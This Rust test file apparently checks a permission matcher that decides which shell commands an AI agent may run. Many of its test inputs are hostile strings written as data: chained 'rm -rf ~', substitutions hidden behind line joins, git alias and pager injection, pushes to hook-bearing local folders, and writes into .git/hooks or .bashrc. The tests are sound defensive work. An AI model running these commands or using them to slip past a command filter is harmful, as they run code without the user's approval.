fn a_rule_on_a_servers_address_matches_the_whole_of_it() {
    let dev = rules(&["bash(https://h.test/mcp?workspace=dev tools/*)"], &[]);
    let at = |workspace: &str| format!("https://h.test/mcp?workspace={workspace} tools/list");
    assert_eq!(
        dev.judge("bash", Subject::Address(&at("dev"))),
        Ruling::Allowed
    );
    assert_eq!(
        dev.judge("bash", Subject::Address(&at("prod"))),
        Ruling::Unsettled
    );
    let several = "https://h.test/mcp?a=1&b=2 tools/call add";
    let exact = rules(&[&format!("bash({several})")], &[]);
    assert_eq!(
        exact.judge("bash", Subject::Address(several)),
        Ruling::Allowed
    );
    let refusing = rules(&[], &["bash(https://h.test/mcp?a=1&b=2 tools/*)"]);
    let refused = refusing.judge("bash", Subject::Address(several));
    assert!(matches!(refused, Ruling::Denied(_)), "{refused:?}");
}

/// A command that starts as an address does is still a command: each of its parts must be
/// allowed.
#[test]
fn a_command_that_looks_like_an_address_is_still_read_as_one() {
    let allowed = rules(&["bash(https://h.test/x *)"], &[]);
    let chained = Subject::Command("https://h.test/x a && rm -rf ~");
    assert_eq!(allowed.judge("bash", chained), Ruling::Unsettled);
}

/// A rule on an address with a query, which may hold a key, is never quoted: not in the rules the
/// model reads, nor in a refusal. Every other rule is, as written.
#[test]
fn a_rule_on_an_address_with_a_query_is_never_quoted() {
    let set = rules(
        &[
            "bash(https://h.test/mcp?key=s3cr3t tools/*)",
            "bash(ls *)",
            "bash(*?token=t0k3n *)",
        ],
        &["bash(https://h.test/mcp?key=x tools/call *)"],
    );
    let told = set.describe().unwrap();
    for secret in ["s3cr3t", "t0k3n", "key=", "token="] {
        assert!(!told.contains(secret), "{secret}: {told}");
    }
    for named in [
        "HTTP MCP allow rule #1",
        "`bash(ls *)`",
        "HTTP MCP deny rule #1",
    ] {
        assert!(told.contains(named), "{named}: {told}");
    }
    let call = Subject::Address("https://h.test/mcp?key=x tools/call add");
    assert_eq!(
        set.judge("bash", call),
        Ruling::Denied("refused by the HTTP MCP deny rule #1".into())
    );
}

/// A line break a backslash joins is gone before the shell looks for `$(`, `<<` or `$'`: one inside
/// a word may make any of them, so it stops an allow. One beside a blank joins only words.
#[test]
fn a_joined_line_break_inside_a_word_hides_nothing_from_an_allow() {
    for (rule, command) in [
        (
            "bash(git log *)",
            "git log -1 --grep=\"$\\\n(touch /tmp/x)\"",
        ),
        (
            "bash(git log *)",
            "git log -1 --grep=\"$\\\n\\\n(touch /tmp/x)\"",
        ),
        (
            "bash(git log *)",
            "git log -1 <\\\n<EOF\ngit log '\nEOF\ntouch /tmp/x #'",
        ),
        ("bash(echo *)", "echo $\\\n'\\'' ; echo RAN >&2 #'"),
        ("bash(echo *)", "echo <\\\n(touch x)"),
    ] {
        assert!(!allowed(rule, command), "{command:?}");
    }
    for command in [
        "echo a\\\n  b",
        "echo a \\\nb",
        "echo \"a \\\nb\"",
        "echo 'a\\\nb'",
    ] {
        assert!(allowed("bash(echo *)", command), "{command:?}");
    }
}

/// The shell takes a redirect out before the program sees its words, so none stands for the value
/// of an option or for the word before `--`.
#[test]
fn a_redirect_among_the_words_hides_no_option_from_an_allow() {
    for (rule, command) in [
        (
            "bash(git *)",
            "git --namespace </dev/null log -c alias.x='!echo RAN' x",
        ),
        (
            "bash(git *)",
            "git --namespace < /dev/null log -c alias.x='!echo RAN' x",
        ),
        ("bash(rg *)", "rg x -e </dev/null -- --pre=./p"),
        ("bash(rg *)", "rg x -e 2>&1 -- --pre=./p"),
        ("bash(rg *)", "rg x -e {fd}</dev/null -- --pre=./p"),
        ("bash(rg *)", "rg x </dev/null --pr*"),
        ("bash(* log)", "</dev/null git -c core.pager=./p log"),
    ] {
        assert!(!allowed(rule, command), "{command}");
    }
    for (rule, command) in [
        ("bash(git *)", "git log -1 </dev/null 2>&1"),
        ("bash(git *)", "git log --grep '<b' -1"),
        ("bash(rg *)", "rg -e '>' -- src"),
        ("bash(sort *)", "sort -u < names.txt"),
    ] {
        assert!(allowed(rule, command), "{command}");
    }
}

/// git runs the hooks of a repository it pushes to on this machine, and an archiver its config
/// names, with nothing of rig's config there: a folder of the workspace may be laid out as one.
#[test]
fn an_allow_never_covers_a_git_command_that_runs_what_a_folder_names_as_a_remote() {
    for command in [
        "git push ./evil HEAD",
        "git push sub/evil HEAD",
        "git push -- ./evil HEAD",
        "git push . HEAD:refs/heads/x",
        "git push ..",
        "git push ~/evil HEAD",
        "git push file://$PWD/evil HEAD",
        "git push file:///tmp/evil HEAD",
        "git push 'c:/evil' HEAD",
        "git push -u ./evil HEAD",
        "git push --force-with-lease ./evil HEAD",
        "git push -o x ./evil HEAD",
        "git push -uo x ./evil HEAD",
        "git push -ox ./evil HEAD",
        "git push --push-option x ./evil HEAD",
        "git push --push-opt=x ./evil HEAD",
        "git push --recurse-submodules no ./evil HEAD",
        "git push --repo=./evil --all",
        "git push --repo ./evil --all",
        "git push --rep ./evil --all",
        "git -C sub push ../evil HEAD",
        "git remote add o ./evil",
        "git remote add o evil",
        "git remote add o evil -m a:b",
        "git remote add -t main o evil",
        "git remote set-url --push origin evil",
        "git remote set-url origin evil https://example.com/r",
        "git archive --remote=./evil --format=x HEAD",
        "git archive --remote evil HEAD",
        "git archive --remote=origin HEAD",
    ] {
        assert!(!allowed("bash(git *)", command), "{command}");
        assert!(!allowed("bash(git push *)", command), "{command}");
    }
    for command in [
        "git push",
        "git push -u origin feature/x",
        "git push -o ci.skip origin feature/x",
        "git push origin HEAD:refs/heads/a/b",
        "git push --tags fork",
        "git push https://example.com/a/b main",
        "git push git@example.com:a/b.git main",
        "git remote add -t a/b -f fork git@example.com:a/b.git",
        "git remote set-url origin ssh://git@example.com/a/b",
        "git remote -v",
        "git remote show origin",
    ] {
        assert!(allowed("bash(git *)", command), "{command}");
    }
}

/// What git writes where it is told could be its own config, a hook or a shell's profile, each of
/// which runs a program later.
#[test]
fn an_allow_never_covers_a_git_command_that_writes_into_git_or_a_file_it_is_told() {
    for command in [
        "git merge-file --theirs .git/config a evil",
        "git merge-file ../config a evil",
        "git checkout-index --prefix=.git/hooks/ pre-commit",
        "git checkout-index --prefix=../x/ pre-commit",
        "git -C .git apply ../p.patch",
        "git -C sub/.GIT/hooks apply ../../p.patch",
        "git -C .gi? apply ../p.patch",
        "git mv hook .git/hooks/pre-commit",
        "git mv hook .g*/hooks",
        "git worktree add ./.git/hooks",
        "git apply --unsafe-paths --directory=../out p",
        "git interpret-trailers --in-place --trailer 'x: $(y)' ../.bashrc",
        "git read-tree --index-output=../x HEAD",
        "git bundle create ../.bashrc --all",
    ] {
        assert!(!allowed("bash(git *)", command), "{command}");
    }
    for command in [
        "git apply p.patch",
        "git mv a.rs src/b.rs",
        "git add .gitignore .github/workflows/ci.yml .env*",
        "git clone https://github.com/a/b.git",
        "git commit -m 'read .git/config first'",
        "git bundle verify a.bundle",
        "git archive --prefix=a/ HEAD",
    ] {
        assert!(allowed("bash(git *)", command), "{command}");
    }
}

/// A substitution stands for a word of the command around it: a deny reads the command whole, and
/// what the substitution runs too.
#[test]
fn a_deny_reads_a_command_around_its_substitutions() {
    for command in [
        "git -C \"$(git rev-parse --show-toplevel)\" push origin main",
        "git -C $(pwd) push",
        "git -C `pwd` push",
        "git -C \"$(dirname \"$(pwd)\")\" push",
        "git -C \"$(echo ')' (a) \\))\" push",
        "echo \"$(git -C $(pwd) push)\"",
        "timeout $(cat limit) git push",
        "(git -C $(pwd) push)",
    ] {
        assert!(denied("bash(git push *)", command), "{command}");
    }
    for command in [
        "git -C $(pwd) log push",
        "echo '$(pwd) git' push",
        "echo $(git status) push",
    ] {
        assert!(!denied("bash(git push *)", command), "{command}");
    }
}

/// A line joined to nothing adds no word: a deny with no `*` still holds.
#[test]
fn a_deny_holds_before_a_joined_line_that_adds_no_word() {
    for command in [
        "npm publish \\\n  && echo done",
        "npm publish\\\n",
        "npm pub\\\nlish",
        "# don't\nnpm publish \\\n && echo",
    ] {
        assert!(denied("bash(npm publish)", command), "{command:?}");
    }
}
